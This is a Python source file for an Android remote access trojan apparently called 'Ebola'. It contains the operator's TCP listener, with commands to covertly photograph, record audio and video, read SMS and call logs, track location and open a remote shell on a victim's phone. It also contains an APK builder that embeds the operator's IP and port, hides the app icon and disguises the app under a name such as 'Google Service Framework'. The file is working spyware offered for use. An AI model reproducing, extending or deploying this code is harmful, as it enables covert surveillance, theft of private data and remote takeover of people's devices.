#!/usr/bin/python
# -*- coding: utf-8 -*-

import sys
import os
import base64
import time
import binascii
import select
import pathlib
import platform
import re
from subprocess import PIPE, run
import subprocess
import shutil
import socket
import tempfile
import threading
import itertools
import queue

sys.stdout.reconfigure(encoding='utf-8')

banner = """\033[1m\033[91m
    ______        ___     ___     _____    ___    ____    ________
   / ____/       / _ |   / _ |   / __ |  / _ |  / __ \  /  __  __/
  / __/         / / / | / / / | | |_/ | / / / | | |_/ / /  / /  / /
 / /___        / /_/ | / /_/ | |  __  / /_/ | | _, _/  / / /__
/_____/       \______/ \____/  |_| |_| \____/  |_| |_|  /_/  /____/

                                       \033[93m- By stevolkov
"""

pattern = '\"(\\d+\\.\\d+).*\"'

def stdOutput(type_=None):
    if type_=="error":col="31m";str="ERROR"
    if type_=="warning":col="33m";str="WARNING"
    if type_=="success":col="32m";str="SUCCESS"
    if type_ == "info":return "\033[1m[\033[33m\033[0m\033[1m\033[33mINFO\033[0m\033[1m] "
    message = "\033[1m[\033[31m\033[0m\033[1m\033["+col+str+"\033[0m\033[1m]\033[0m "
    return message


def animate(message):
    chars = "/â€”\\|"
    for char in chars:
        sys.stdout.write("\r"+stdOutput("info")+"\033[1m"+message+"\033[31m"+char+"\033[0m")
        time.sleep(.1)
        sys.stdout.flush()

def clearDirec():
    if(platform.system() == 'Windows'):
        clear = lambda: os.system('cls')
        direc = "\\"
    else:
        clear = lambda: os.system('clear')
        direc = "/"
    return clear,direc

clear,direc = clearDirec()
if not os.path.isdir(os.getcwd()+direc+"Dumps"):
    os.makedirs("Dumps")

def is_valid_ip(ip):
    m = re.match(r"^(\d{1,3})\.(\d{1,3})\.(\d{1,3})\.(\d{1,3})$", ip)
    return bool(m) and all(map(lambda n: 0 <= int(n) <= 255, m.groups()))

def is_valid_port(port):
    i = 1 if port.isdigit() and len(port)>1  else  0
    return i

def execute(command):
    return run(command, stdout=PIPE, stderr=PIPE, universal_newlines=True, shell=True)

def executeCMD(command,queue):
    result = run(command, stdout=PIPE, stderr=PIPE, universal_newlines=True, shell=True)
    queue.put(result)
    return result


def getpwd(name):
    return os.getcwd()+direc+name;

def help():
    helper="""
    Usage:
    deviceInfo                 --> returns basic info of the device
    camList                    --> returns cameraID  
    takepic [cameraID]         --> Takes picture from camera
    startVideo [cameraID]      --> starts recording the video
    stopVideo                  --> stop recording the video and return the video file
    startAudio                 --> starts recording the audio
    stopAudio                  --> stop recording the audio
    getSMS [inbox|sent]        --> returns inbox sms or sent sms in a file 
    getCallLogs                --> returns call logs in a file
    shell                      --> starts a interactive shell of the device
    vibrate [number_of_times]  --> vibrate the device number of time
    getLocation                --> return the current location of the device
    getIP                      --> returns the ip of the device
    getSimDetails              --> returns the details of all sim of the device
    clear                      --> clears the screen
    getClipData                --> return the current saved text from the clipboard
    getMACAddress              --> returns the mac address of the device
    exit                       --> exit the interpreter
    """
    print(helper)

def getImage(client):
    print(stdOutput("info")+"\033[0mTaking Image")
    timestr = time.strftime("%Y%m%d-%H%M%S")
    flag=0
    filename ="Dumps"+direc+"Image_"+timestr+'.jpg'
    imageBuffer=recvall(client) 
    imageBuffer = imageBuffer.strip().replace("END123","").strip()
    if imageBuffer=="":
        print(stdOutput("error")+"Unable to connect to the Camera\n")
        return
    with open(filename,'wb') as img:    
        try:
            imgdata = base64.b64decode(imageBuffer)
            img.write(imgdata)
            print(stdOutput("success")+"Succesfully Saved in \033[1m\033[32m"+getpwd(filename)+"\n")
        except binascii.Error as e:
            flag=1
            print(stdOutput("error")+"Not able to decode the Image\n")
    if flag == 1:
        os.remove(filename)

def readSMS(client,data):
    print(stdOutput("info")+"\033[0mGetting "+data+" SMS")
    msg = "start"
    timestr = time.strftime("%Y%m%d-%H%M%S")
    filename = "Dumps"+direc+data+"_"+timestr+'.txt'
    flag =0
    with open(filename, 'w',errors="ignore", encoding="utf-8") as txt:
        msg = recvall(client)
        try:
            txt.write(msg)
            print(stdOutput("success")+"Succesfully Saved in \033[1m\033[32m"+getpwd(filename)+"\n")
        except UnicodeDecodeError:
            flag = 1
            print(stdOutput("error")+"Unable to decode the SMS\n")
    if flag == 1:
        os.remove(filename)

def getFile(filename,ext,data):
    fileData = "Dumps"+direc+filename+"."+ext
    flag=0
    with open(fileData, 'wb') as file:
        try:
            rawFile = base64.b64decode(data)
            file.write(rawFile)
            print(stdOutput("success")+"Succesfully Downloaded in \033[1m\033[32m"+getpwd(fileData)+"\n")
        except binascii.Error:
            flag=1
            print(stdOutput("error")+"Not able to decode the Audio File")
    if flag == 1:
        os.remove(filename)

def putFile(filename):
    data = open(filename, "rb").read()
    encoded = base64.b64encode(data)
    return encoded

def shell(client):
    msg = "start"
    command = "ad"
    while True:
        msg = recvallShell(client)
        if "getFile" in msg:
            msg=" "
            msg1 = recvall(client)
            msg1 = msg1.replace("\nEND123\n","")
            filedata = msg1.split("|_|")
            getFile(filedata[0],filedata[1],filedata[2])
            
        if "putFile" in msg:
            msg=" "
            sendingData=""
            filename = command.split(" ")[1].strip()
            file = pathlib.Path(filename)
            if file.exists():
                encoded_data = putFile(filename).decode("UTF-8")
                filedata = filename.split(".")
                sendingData+="putFile"+"<"+filedata[0]+"<"+filedata[1]+"<"+encoded_data+"END123\n"
                client.send(sendingData.encode("UTF-8"))
                print(stdOutput("success")+f"Succesfully Uploaded the file \033[32m{filedata[0]+'.'+filedata[1]} in /sdcard/temp/")
            else:
                print(stdOutput("error")+"File not exist")

        if "Exiting" in msg:
            print("\033[1m\033[33m----------Exiting Shell----------\n")
            return
        msg = msg.split("\n")
        for i in msg[:-2]:
            print(i)   
        print(" ")
        command = input("\033[1m\033[36mebola@shell:~$\033[0m \033[1m")
        command = command+"\n"
        if command.strip() == "clear":
            client.send("test\n".encode("UTF-8"))
            clear()
        else:
            client.send(command.encode("UTF-8"))        

def getLocation(sock):
    msg = "start"
    while True:
        msg = recvall(sock)
        msg = msg.split("\n")
        for i in msg[:-2]:
            print(i)   
        if("END123" in msg):
            return
        print(" ")     

def recvall(sock):
    buff=""
    data = ""
    while "END123" not in data:
        data = sock.recv(4096).decode("UTF-8","ignore")
        buff+=data
    return buff


def recvallShell(sock):
    buff=""
    data = ""
    ready = select.select([sock], [], [], 3)
    while "END123" not in data:
        if ready[0]:
            data = sock.recv(4096).decode("UTF-8","ignore")
            buff+=data
        else:
            buff="bogus"
            return buff
    return buff

def stopAudio(client):
    print(stdOutput("info")+"\033[0mDownloading Audio")
    timestr = time.strftime("%Y%m%d-%H%M%S")
    data= ""
    flag =0
    data=recvall(client) 
    data = data.strip().replace("END123","").strip()
    filename = "Dumps"+direc+"Audio_"+timestr+".mp3"
    with open(filename, 'wb') as audio:
        try:
            audioData = base64.b64decode(data)
            audio.write(audioData)
            print(stdOutput("success")+"Succesfully Saved in \033[1m\033[32m"+getpwd(filename))
        except binascii.Error:
            flag=1
            print(stdOutput("error")+"Not able to decode the Audio File")
    print(" ")
    if flag == 1:
        os.remove(filename)


def stopVideo(client):
    print(stdOutput("info")+"\033[0mDownloading Video")
    timestr = time.strftime("%Y%m%d-%H%M%S")
    data= ""
    flag=0
    data=recvall(client) 
    data = data.strip().replace("END123","").strip()
    filename = "Dumps"+direc+"Video_"+timestr+'.mp4' 
    with open(filename, 'wb') as video:
        try:
            videoData = base64.b64decode(data)
            video.write(videoData)
            print(stdOutput("success")+"Succesfully Saved in \033[1m\033[32m"+getpwd(filename))
        except binascii.Error:
            flag = 1
            print(stdOutput("error")+"Not able to decode the Video File\n")
    if flag == 1:
        os.remove("Video_"+timestr+'.mp4')

def callLogs(client):
    print(stdOutput("info")+"\033[0mGetting Call Logs")
    msg = "start"
    timestr = time.strftime("%Y%m%d-%H%M%S")
    msg = recvall(client)
    filename = "Dumps"+direc+"Call_Logs_"+timestr+'.txt'
    if "No call logs" in msg:
        msg.split("\n")
        print(msg.replace("END123","").strip())
        print(" ")
    else:
        with open(filename, 'w',errors="ignore", encoding="utf-8") as txt:
            txt.write(msg)
            txt.close()
            print(stdOutput("success")+"Succesfully Saved in \033[1m\033[32m"+getpwd(filename)+"\033[0m")
            if not os.path.getsize(filename):
                os.remove(filename)

def get_shell(ip,port):
    soc = socket.socket() 
    soc = socket.socket(type=socket.SOCK_STREAM)
    try:
        # Restart the TCP server on exit
        soc.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        soc.bind((ip, int(port)))
    except Exception as e:
        print(stdOutput("error")+"\033[1m %s"%e);exit()

    soc.listen(2)
    print(banner)
    while True:
        que = queue.Queue()
        t = threading.Thread(target=connection_checker,args=[soc,que])
        t.daemon = True
        t.start()
        while t.is_alive(): animate("Waiting for Connections  ")
        t.join()
        conn, addr = que.get()
        clear()
        print("\033[1m\033[33mGot connection from \033[31m"+"".join(str(addr))+"\033[0m")
        print(" ")
        while True:
            msg = conn.recv(4024).decode("UTF-8")
            if(msg.strip() == "IMAGE"):
                getImage(conn)
            elif("readSMS" in msg.strip()):
                content = msg.strip().split(" ")
                data = content[1]
                readSMS(conn,data)
            elif(msg.strip() == "SHELL"):
                shell(conn)
            elif(msg.strip() == "getLocation"):
                getLocation(conn)
            elif(msg.strip() == "stopVideo123"):
                stopVideo(conn)
            elif(msg.strip() == "stopAudio"):
                stopAudio(conn)
            elif(msg.strip() == "callLogs"):
                callLogs(conn)
            elif(msg.strip() == "help"):
                help()
            else:
                print(stdOutput("error")+msg) if "Unknown Command" in msg else print("\033[1m"+msg) if "Hello there" in msg else print(msg)
            message_to_send = input("\033[1m\033[36mInterpreter:/> \033[0m")+"\n"
            conn.send(message_to_send.encode("UTF-8"))
            if message_to_send.strip() == "exit":
                print(" ")
                print("\033[1m\033[32m\t (âˆ— ï½¥â€¿ï½¥)ï¾‰ã‚›\033[0m")
                sys.exit()
            if(message_to_send.strip() == "clear"):clear()


def connection_checker(socket,queue):
    conn, addr = socket.accept()
    queue.put([conn,addr])
    return conn,addr


def _project_root():
    return os.path.dirname(os.path.abspath(__file__))


def _escape_java_string(value):
    """Echappe une chaine pour l'inserer dans un litteral Java entre guillemets."""
    return str(value).replace("\\", "\\\\").replace('"', '\\"')


def _escape_android_string(value):
    """Echappe un nom pour un <string> Android (apostrophes, XML, @/?)."""
    text = " ".join(str(value).replace("\r", " ").replace("\n", " ").split())
    if not text:
        raise ValueError("nom d'application vide")
    text = (text.replace("\\", "\\\\")
                .replace("'", "\\'")
                .replace('"', '\\"')
                .replace("&", "&amp;")
                .replace("<", "&lt;")
                .replace(">", "&gt;"))
    if text[0] in ("@", "?"):
        text = "\\" + text
    return text


def _patch_strings_xml(strings_path, app_name):
    """Remplace le nom affiche de l'application dans strings.xml."""
    with open(strings_path, "r", encoding="utf-8") as f:
        src = f.read()
    escaped = _escape_android_string(app_name)
    # Le nom par defaut est encore cite dans le texte d'aide d'accessibilite.
    # On remplace d'abord ces occurrences, puis la balise app_name : ainsi un
    # nom contenant lui-meme "Google Service Framework" n'est pas duplique.
    new_src = src.replace("Google Service Framework", escaped)
    new_src, n_app = re.subn(r'(<string\s+name="app_name">).*?(</string>)',
                             lambda m: m.group(1) + escaped + m.group(2),
                             new_src, count=1, flags=re.S)
    if n_app != 1:
        raise RuntimeError(f"strings.xml: app_name introuvable ({n_app})")
    with open(strings_path, "w", encoding="utf-8", newline="") as f:
        f.write(new_src)


def _patch_config_java(config_path, ip, port, icon, token=None, ui=None):
    """Met a jour IP/port/icon/TOKEN/UI dans config.java."""
    if ui not in (None, "classic", "messenger"):
        raise ValueError(f"UI inconnue: {ui}")
    with open(config_path, "r", encoding="utf-8") as f:
        src = f.read()
    new_src, n_ip = re.subn(r'(public\s+static\s+String\s+IP\s*=\s*)"[^"]*"',
                            lambda m: m.group(1) + '"' + _escape_java_string(ip) + '"', src, count=1)
    new_src, n_port = re.subn(r'(public\s+static\s+String\s+port\s*=\s*)"[^"]*"',
                              lambda m: m.group(1) + '"' + _escape_java_string(port) + '"', new_src, count=1)
    # config.icon=true signifie "masquer l'icone" cote MainActivity.
    # L'option CLI --icon signifie au contraire "icone visible" (defaut = masquee).
    new_src, n_icon = re.subn(r'(public\s+static\s+boolean\s+icon\s*=\s*)(true|false)',
                              lambda m: m.group(1) + ("false" if icon else "true"), new_src, count=1)
    new_src, n_mess = re.subn(r'(public\s+static\s+boolean\s+MESSENGER\s*=\s*)(true|false)',
                              lambda m: m.group(1) + ("true" if ui == "messenger" else "false"),
                              new_src, count=1)
    n_tok = 0
    if token is not None:
        new_src, n_tok = re.subn(r'(public\s+static\s+String\s+TOKEN\s*=\s*)"[^"]*"',
                                 lambda m: m.group(1) + '"' + _escape_java_string(token) + '"', new_src, count=1)
    if (n_ip != 1 or n_port != 1 or n_icon != 1 or n_mess != 1
            or (token is not None and n_tok != 1)):
        raise RuntimeError(
            f"config.java: champs introuvables (IP={n_ip}, port={n_port}, icon={n_icon}, "
            f"MESSENGER={n_mess}, TOKEN={n_tok})")
    with open(config_path, "w", encoding="utf-8") as f:
        f.write(new_src)


def _run_icon_generator(icon_path, res_dir):
    """Genere les mipmaps + icones adaptatives via tools/IconGenerator.java (JDK)."""
    script = os.path.join(_project_root(), "tools", "IconGenerator.java")
    if not os.path.isfile(script):
        print(stdOutput("error") + "\033[1mtools/IconGenerator.java introuvable\033[0m")
        return False
    java = shutil.which("java")
    if not java:
        print(stdOutput("error") + "\033[1mJava introuvable : JDK 17 requis pour generer l'icone "
              "et compiler l'APK\033[0m")
        return False
    cmd = [java, "-Djava.awt.headless=true", script,
           os.path.abspath(icon_path), os.path.abspath(res_dir)]
    try:
        proc = subprocess.run(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                              text=True, encoding="utf-8", errors="replace")
    except Exception as e:
        print(stdOutput("error") + f"\033[1mEchec generation icone: {e}\033[0m")
        return False
    out = (proc.stdout or "").strip()
    if out:
        print(stdOutput("info") + "\033[0m\033[1m" + out + "\033[0m")
    if proc.returncode != 0:
        err = (proc.stderr or out or "").strip()
        print(stdOutput("error") + "\033[1mGeneration icone impossible"
              + (": " + err if err else "") + "\033[0m")
        return False
    return True


def _find_android_sdk():
    """Cherche le SDK Android (ANDROID_HOME, emplacements standards)."""
    candidates = [
        os.environ.get("ANDROID_HOME"),
        os.environ.get("ANDROID_SDK_ROOT"),
        os.path.join(os.path.expanduser("~"), "AppData", "Local", "Android", "Sdk"),
        "C:\\android-sdk",
        os.path.join(os.path.expanduser("~"), "Android", "Sdk"),
    ]
    for c in candidates:
        if c and os.path.isdir(os.path.join(c, "platforms")):
            return c
    return None


def _build_with_gradle(ip, port, output, icon=None, token=None,
                       app_name=None, app_icon=None, ui=None):
    """Compile Android_Code avec Gradle (aucun Compiled_apk requis)."""
    root = _project_root()
    android_dir = os.path.join(root, "Android_Code")
    config_path = os.path.join(android_dir, "app", "src", "main", "java",
                               "com", "example", "reverseshell2", "config.java")
    if not os.path.isfile(config_path):
        print(stdOutput("error") + "\033[1mAndroid_Code introuvable: " + config_path + "\033[0m")
        return False
    if ui not in (None, "classic", "messenger"):
        print(stdOutput("error") + f"\033[1mUI inconnue: {ui} (classic ou messenger)\033[0m")
        return False
    if app_name is not None and not str(app_name).strip():
        print(stdOutput("error") + "\033[1m--app-name ne peut pas etre vide\033[0m")
        return False
    if app_icon is not None and not os.path.isfile(app_icon):
        print(stdOutput("error") + "\033[1mIcone introuvable: " + str(app_icon) + "\033[0m")
        return False

    res_dir = os.path.join(android_dir, "app", "src", "main", "res")
    strings_path = os.path.join(res_dir, "values", "strings.xml")
    if not os.path.isdir(res_dir) or not os.path.isfile(strings_path):
        print(stdOutput("error") + "\033[1mRessources Android introuvables: " + res_dir + "\033[0m")
        return False

    with open(config_path, "rb") as f:
        original_config_bytes = f.read()

    # Sauvegarde complete de res/ (nom, icone, strings.xml) pour restauration
    # systematique apres le build, meme en cas d'erreur.
    backup_root = tempfile.mkdtemp(prefix="ebolarat_build_")
    backup_config = os.path.join(backup_root, "config.java")
    backup_res = os.path.join(backup_root, "res")
    try:
        with open(backup_config, "wb") as f:
            f.write(original_config_bytes)
        shutil.copytree(res_dir, backup_res)
    except Exception as e:
        shutil.rmtree(backup_root, ignore_errors=True)
        print(stdOutput("error") + f"\033[1mSauvegarde des ressources impossible: {e}\033[0m")
        return False

    local_props_path = os.path.join(android_dir, "local.properties")
    created_local_props = False
    try:
        # En mode messagerie, l'icone doit rester visible dans le lanceur.
        visible_icon = True if icon else (ui == "messenger")
        _patch_config_java(config_path, ip, port, visible_icon, token, ui=ui)
        if app_name is not None:
            _patch_strings_xml(strings_path, app_name)
            print(stdOutput("info") + "\033[0m\033[1mNom de l'application: "
                  + str(app_name).strip() + "\033[0m")
        if app_icon is not None:
            print(stdOutput("info") + "\033[0m\033[1mGeneration de l'icone personnalisee...\033[0m")
            if not _run_icon_generator(app_icon, res_dir):
                return False
        env = os.environ.copy()
        sdk = _find_android_sdk()
        if sdk:
            env["ANDROID_HOME"] = sdk
            env["ANDROID_SDK_ROOT"] = sdk
            if not os.path.isfile(local_props_path):
                with open(local_props_path, "w", encoding="utf-8") as f:
                    f.write("sdk.dir=" + sdk.replace("\\", "/") + "\n")
                created_local_props = True
        else:
            print(stdOutput("warning") + "\033[1mSDK Android non detecte (ANDROID_HOME/ANDROID_SDK_ROOT). "
                  "Gradle utilisera local.properties ou Android Studio.\033[0m")

        print(stdOutput("info") + "\033[0mConstruction de l'APK avec Gradle (Android_Code)...")
        if platform.system() == "Windows":
            gradlew = os.path.join(android_dir, "gradlew.bat")
            cmd = ["cmd.exe", "/c", gradlew, "assembleDebug", "--no-daemon"]
        else:
            gradlew = os.path.join(android_dir, "gradlew")
            cmd = ["/bin/sh", gradlew, "assembleDebug", "--no-daemon"]
            try:
                os.chmod(gradlew, 0o755)
            except Exception:
                pass
        if not os.path.isfile(gradlew):
            print(stdOutput("error") + "\033[1mgradlew introuvable dans Android_Code\033[0m")
            return False

        try:
            proc = subprocess.run(cmd, cwd=android_dir, env=env)
        except Exception as e:
            print(stdOutput("error") + f"\033[1mEchec lancement Gradle: {e}\033[0m")
            return False
        if proc.returncode != 0:
            print(stdOutput("error") + f"\033[1mBuild Gradle echoue (code {proc.returncode}). "
                  "Verifiez que le SDK Android et JDK 17 sont installes.\033[0m")
            return False

        built_apk = os.path.join(android_dir, "app", "build", "outputs", "apk", "debug", "app-debug.apk")
        if not os.path.isfile(built_apk):
            print(stdOutput("error") + f"\033[1mAPK genere introuvable: {built_apk}\033[0m")
            return False
        out_path = output if output else "karma.apk"
        out_path = os.path.abspath(out_path)
        out_dir = os.path.dirname(out_path)
        if out_dir and not os.path.isdir(out_dir):
            os.makedirs(out_dir, exist_ok=True)
        shutil.copyfile(built_apk, out_path)
        print(stdOutput("success") + "\033[1mAPK compile et signe (debug) dans \033[1m\033[32m"
              + out_path + "\033[0m")
        return True
    finally:
        # Restaure config.java a l'identique (octets d'origine) pour ne pas
        # laisser le depot modifie.
        try:
            with open(config_path, "wb") as f:
                f.write(original_config_bytes)
        except Exception:
            pass
        # Restaure toutes les ressources (strings.xml, icones, drawables)
        try:
            if os.path.isdir(res_dir):
                shutil.rmtree(res_dir)
            shutil.copytree(backup_res, res_dir)
            shutil.rmtree(backup_root, ignore_errors=True)
        except Exception as restore_err:
            print(stdOutput("error") + "\033[1mRestauration des ressources impossible: "
                  + str(restore_err) + ". Sauvegarde conservee dans " + backup_root + "\033[0m")
        if created_local_props:
            try:
                os.remove(local_props_path)
            except Exception:
                pass


def _build_with_compiled_apk(ip, port, output, icon=None):
    """Ancienne methode : patch config.smali puis rebuild via apktool (necessite Compiled_apk)."""
    editor = os.path.join(_project_root(), "Compiled_apk", "smali", "com", "example",
                          "reverseshell2", "config.smali")
    try:
        with open(editor, "r") as f:
            file = f.readlines()
        #Very much uncertaninity but cant think any other way to do it xD
        file[18] = file[18][:21] + "\"" + ip + "\"" + "\n"
        file[23] = file[23][:21] + "\"" + port + "\"" + "\n"
        file[28] = file[28][:15] + " 0x0" + "\n" if icon else file[28][:15] + " 0x1" + "\n"
        str_file = "".join([str(elem) for elem in file])
        with open(editor, "w") as f:
            f.write(str_file)
    except Exception as e:
        print(e)
        return False
    java_version = execute("java -version")
    if java_version.returncode:
        print(stdOutput("error") + "Java not installed or found")
        return False
    print(stdOutput("info") + "\033[0mGenerating APK")
    outFileName = output if output else "karma.apk"
    que = queue.Queue()
    t = threading.Thread(target=executeCMD, args=["java -jar Jar_utils/apktool.jar b Compiled_apk  -o " + outFileName, que],)
    t.start()
    while t.is_alive(): animate("Building APK ")
    t.join()
    print(" ")
    resOut = que.get()
    if not resOut.returncode:
        print(stdOutput("success") + "Successfully apk built in \033[1m\033[32m" + getpwd(outFileName) + "\033[0m")
        print(stdOutput("info") + "\033[0mSigning the apk")
        t = threading.Thread(target=executeCMD, args=["java -jar Jar_utils/sign.jar -a " + outFileName + " --overwrite", que],)
        t.start()
        while t.is_alive(): animate("Signing Apk ")
        t.join()
        print(" ")
        resOut = que.get()
        if not resOut.returncode:
            print(stdOutput("success") + "Successfully signed the apk \033[1m\033[32m" + outFileName + "\033[0m")
            return True
        else:
            print("\r" + resOut.stderr)
            print(stdOutput("error") + "Signing Failed")
            return False
    else:
        print("\r" + resOut.stderr)
        print(stdOutput("error") + "Building Failed")
        return False


def build(ip, port, output, icon=None, token=None,
          app_name=None, app_icon=None, ui=None):
    """Construit l'APK configure avec IP/port.

    - Si Compiled_apk/smali/.../config.smali existe : ancienne methode apktool
      (options --app-name/--app-icon/--ui non supportees).
    - Sinon : compilation directe du projet Android_Code avec Gradle
      (IP/port/icon/token/UI dans config.java, nom dans strings.xml, icone
      generee dans res/, le tout restaure ensuite).
    """
    smali_config = os.path.join(_project_root(), "Compiled_apk", "smali", "com", "example",
                                "reverseshell2", "config.smali")
    if os.path.isfile(smali_config):
        if app_name is not None or app_icon is not None or (ui and ui != "classic"):
            print(stdOutput("error") + "\033[1m--app-name, --app-icon et --ui necessitent "
                  "le build Gradle (Compiled_apk present : methode apktool incompatible)\033[0m")
            return False
        ok = _build_with_compiled_apk(ip, port, output, icon=icon)
    else:
        print(stdOutput("info") + "\033[0m\033[1mCompiled_apk absent : compilation via Android_Code/Gradle\033[0m")
        ok = _build_with_gradle(ip, port, output, icon=icon, token=token,
                                app_name=app_name, app_icon=app_icon, ui=ui)
    if not ok:
        return False
    print(" ")
    return True

